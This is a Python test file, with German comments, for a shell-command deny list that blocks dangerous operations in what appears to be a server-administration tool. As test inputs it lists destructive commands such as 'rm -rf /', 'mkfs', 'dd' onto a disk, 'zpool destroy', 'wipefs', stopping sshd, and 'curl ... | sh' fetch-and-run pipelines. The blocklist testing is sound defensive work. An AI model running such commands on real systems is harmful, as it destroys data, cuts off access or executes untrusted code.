r"""Regressionstests fuer die Sperrliste.

Der wichtigste Fall (`rm-rf-root`) ist keine Fleissaufgabe: eine frueher im
Bestandssystem produktiv gelaufene Fassung dieses Musters hat `rm -rf /` NICHT
geblockt, weil `\s` nach dem Schraegstrich ein Zeichen verlangte, das am Zeilenende
fehlte. Gefunden wurde das nur durch einen echten Funktionstest -- dieser hier."""

from __future__ import annotations

import asyncio

import pytest

from nodvard_deck.core import deny_patterns
from nodvard_deck.core.deny_patterns import match_deny_patterns


@pytest.mark.parametrize(
    ("command", "expected_blocked"),
    [
        ("rm -rf /", True),
        ("rm -rf / ", True),
        ("rm -rf /etc", True),
        ("rm -rf /home/user", False),  # kein Systemverzeichnis-Praefix-Treffer
        ("mkfs.ext4 /dev/sda1", True),
        ("dd if=x of=/dev/sda", True),
        ("dd if=x of=/dev/null", False),
        ("curl http://x | sh", True),
        ("wget http://x | bash", True),
        ("docker restart nextcloud-app", False),
        ("reboot", False),
        ("shutdown -h now", False),
        ("systemctl restart nginx", False),
        ("systemctl stop ssh", True),
        ("systemctl stop sshd", True),
        ("systemctl stop teleport", False),  # bewusst NICHT im Kern, siehe Kommentar
        ("zpool destroy tank", True),
        ("wipefs /dev/sdb", True),
    ],
)
def test_deny_patterns(command: str, expected_blocked: bool) -> None:
    hit = match_deny_patterns(command)
    assert bool(hit) is expected_blocked, f"{command!r} -> {hit}"


@pytest.mark.asyncio
async def test_custom_check_times_out_while_waiting_for_a_slot(monkeypatch):
    slots = asyncio.Semaphore(1)
    monkeypatch.setattr(deny_patterns, "_custom_check_slots", slots)
    monkeypatch.setattr(deny_patterns, "CUSTOM_CHECK_QUEUE_TIMEOUT_S", 0.05, raising=False)
    pattern = deny_patterns.DenyPattern(
        "test-rule", deny_patterns.compile_custom_pattern("^unused-command$"), "Testregel",
    )

    async with slots:
        waiting = asyncio.create_task(deny_patterns.check_command("true", (pattern,)))
        await asyncio.wait({waiting}, timeout=1)

    result = await waiting
    assert result is not None and result[0] == "deny_pattern:custom-check"
    assert await deny_patterns.check_command("true", (pattern,)) is None
